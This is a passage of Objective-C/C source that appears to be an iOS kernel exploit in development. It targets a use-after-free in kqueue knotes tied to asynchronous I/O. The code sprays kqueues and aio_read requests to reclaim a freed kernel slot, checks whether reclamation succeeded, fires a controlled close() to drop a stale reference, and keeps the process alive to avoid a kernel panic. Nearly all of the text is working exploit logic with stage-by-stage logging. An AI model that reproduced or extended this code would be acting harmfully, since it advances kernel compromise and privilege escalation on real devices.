        p205_log([NSString stringWithFormat:@"[S2] OVERLAP r=%d X=0x%llx keep=%d (stale K_old) kqT=%d (own K_new, idx=%d tag=0x%llx) — keep left OPEN", r, (unsigned long long)X, keep, kqT, overlapIdx, (unsigned long long)overlapNewTag]);
        break;
    }

    g_p205_closer_stop = 1;
    __sync_lock_test_and_set(&g_p205_closer_go, 0);
    pthread_join(closer, NULL);

    if (overlapRound < 0 || X == 0 || kqT < 0) {
        p205_log([NSString stringWithFormat:@"[S2] No overlap captured (eagainHits=%d) — clean stop, no extra puts.", eagainHits]);
        close(file); free(rbuf); free(occ);
        if (lfd >= 0) { close(lfd); g_p205_lfd = -1; }
        return [NSString stringWithFormat:@"p205h v3: no overlap this run (eagain=%d), clean stop.", eagainHits];
    }

    /* D1' — run non-blocking kevent on kqT FIRST (K_new is X's OWN genuine knote: normal lifecycle for X,
     * exactly like TestC). keep (and stale K_old on it) is NEVER touched here. */
    struct kevent kevs[16]; struct timespec tsZero = {0, 0};
    errno = 0;
    int krDrain = kevent(kqT, NULL, 0, kevs, 16, &tsZero);
    int keDrain = errno;
    usleep(5000);
    uint64_t postKeepS[16], postKeepU[16];
    int nKeepAfterD1 = p205_harvest_sdata(keep, postKeepS, postKeepU, 16, NULL);
    int keepStillHasX = 0;
    for (int i = 0; i < nKeepAfterD1; i++) if (postKeepS[i] == X) keepStillHasX++;
    p205_log([NSString stringWithFormat:@"[D1'] kevent(kqT=%d) SURVIVED ret=%d errno=%d (K_new drained on X itself). keep sdata knotes=%d, pointing at X=0x%llx: %d", kqT, krDrain, keDrain, nKeepAfterD1, (unsigned long long)X, keepStillHasX]);

    /* Close the 3 NON-overlap spray kqueues cleanly (their knotes do not point at X) to free AIO budget.
     * Never close kqT (leak it untouched) and never touch keep. */
    for (int i = 0; i < 4; i++) {
        int fdi = vskq[i];
        if (i == overlapIdx || fdi < 0) continue;
        uint64_t tS[32], tU[32];
        int nn = p205_harvest_sdata(fdi, tS, tU, 32, NULL);
        int anyX = 0;
        for (int j = 0; j < nn; j++) if (tS[j] == X) anyX = 1;
        if (anyX) {
            p205_log([NSString stringWithFormat:@"[D2-clean] vskq[%d] fd=%d also has sdata==X — LEAKING untouched.", i, fdi]);
            continue;
        }
        struct kevent tmpK[16]; struct timespec ts0 = {0, 0};
        (void)kevent(fdi, NULL, 0, tmpK, 16, &ts0);
        close(fdi);
        vskq[i] = -1;
    }

    if (keepStillHasX == 0) {
        p205_log(@"[D1'] Stale K_old on keep no longer attached/pointing to X — clean stop without blind put (fds leaked safely).");
        if (lfd >= 0) { close(lfd); g_p205_lfd = -1; }
        return @"p205h v3: D1' clean (stale knote detached normally). Log p205h_log.txt";
    }

    /* D3' — in-type reclaim spray for slot X while keep + stale K_old stay attached and UNTOUCHED.
     * NO kevent / aio_return / aio_cancel on rkq or rcbs so fresh awe keeps all its own refs. */
    int reclaimedIdx = -1; uint64_t reclaimTag = 0;
    enum { MAXRK = 16 };
    int rkq[MAXRK]; for (int i = 0; i < MAXRK; i++) rkq[i] = -1;
    uint64_t rtag[MAXRK]; for (int i = 0; i < MAXRK; i++) rtag[i] = 0;
    struct aiocb *rcbs = calloc(MAXRK, sizeof(struct aiocb));
    int nSprayOk = 0, nSprayEagain = 0;

    for (int batch = 0; batch < 4 && reclaimedIdx < 0; batch++) {
        int base = batch * 4;
        for (int i = 0; i < 4; i++) {
            int idx = base + i;
            rkq[idx] = kqueue();
            if (rkq[idx] < 0) continue;
            uint64_t tag = 0xD205C3000000ULL | (uint64_t)idx;
            rtag[idx] = tag;
            p205_fill_file_cb(&rcbs[idx], file, rbuf, 16, SIGEV_KEVENT, rkq[idx], tag);
            int rc = p205_do_aio_read(&rcbs[idx]);
            if (rc == 0) nSprayOk++;
            else if (errno == EAGAIN) nSprayEagain++;
        }
        usleep(20000);
        for (int i = base; i < base + 4; i++) {
            if (rkq[i] < 0) continue;
            uint64_t tS[16], tU[16];
            int nn = p205_harvest_sdata(rkq[i], tS, tU, 16, NULL);
            for (int j = 0; j < nn; j++) {
                if (tS[j] == X && tU[j] == rtag[i] && reclaimedIdx < 0) { reclaimedIdx = i; reclaimTag = tU[j]; }
            }
        }
        p205_log([NSString stringWithFormat:@"[D3'] reclaim batch %d: sprayOk=%d EAGAIN=%d slot X reclaimedByBatchIdx=%d", batch, nSprayOk, nSprayEagain, reclaimedIdx]);
        if (nSprayEagain >= 6) { p205_log(@"[D3'] hitting AIO EAGAIN budget — stopping spray to avoid hammering."); break; }
    }

    if (reclaimedIdx < 0) {
        p205_log([NSString stringWithFormat:@"[D3'] Slot X=0x%llx NOT reclaimed within bound; stale K_old on keep=%d STILL attached. Leaving keep + all fds open and HOLDING process (no blind close). Pull log via USB before force-quit.", (unsigned long long)X, keep]);
        p205h_start_hold();
        if (lfd >= 0) { close(lfd); g_p205_lfd = -1; }
        return @"p205h v3: K_old live on keep but X un-reclaimed; process held open. Pull p205h_log.txt BEFORE force-quit.";
    }

    /* D4' — SINGLE f_detach-only put on reclaimed X via close(keep). Never calls kevent (no f_event double-put). */
    int keepXBefore = p205h_count_sdata(keep, X);
    p205_log([NSString stringWithFormat:@"[D4'] UAF SLOT X=0x%llx RECLAIMED by fresh awe (rkqIdx=%d rkqFd=%d tag=0x%llx, K_old on keep=%d count=%d). Firing SINGLE close(keep) f_detach-only put...", (unsigned long long)X, reclaimedIdx, rkq[reclaimedIdx], (unsigned long long)reclaimTag, keep, keepXBefore]);
    close(keep); keep = -1;
    usleep(5000);
    uint64_t tS[16], tU[16];
    int nnAfter = p205_harvest_sdata(rkq[reclaimedIdx], tS, tU, 16, NULL);
    int ownKnoteStillThere = 0;
    for (int j = 0; j < nnAfter; j++) if (tS[j] == X && tU[j] == reclaimTag) ownKnoteStillThere++;
    p205_log([NSString stringWithFormat:@"[D4'] SURVIVED close(keep) single f_detach put on reclaimed awe X=0x%llx! Owner knote K_R on rkq[%d] still attached with sdata==X and matching tag: %d (sdata knotes on rkq=%d).", (unsigned long long)X, reclaimedIdx, ownKnoteStillThere, nnAfter]);
    p205_log(@"[DONE] Holding process open (keep-alive thread) so exit teardown does NOT fire blind puts before inspection. hasKread=NO. Pull p205h_log.txt via USB BEFORE force-quitting (force-quit may trigger exit-teardown panic).");

    p205h_start_hold();
    if (lfd >= 0) { close(lfd); g_p205_lfd = -1; }
    return [NSString stringWithFormat:@"p205h v3: RECLAIMED X=0x%llx + SURVIVED close(keep) single put (K_R attached=%d). Process HELD OPEN — pull log before force-quit.", (unsigned long long)X, ownKnoteStillThere];
}

@end
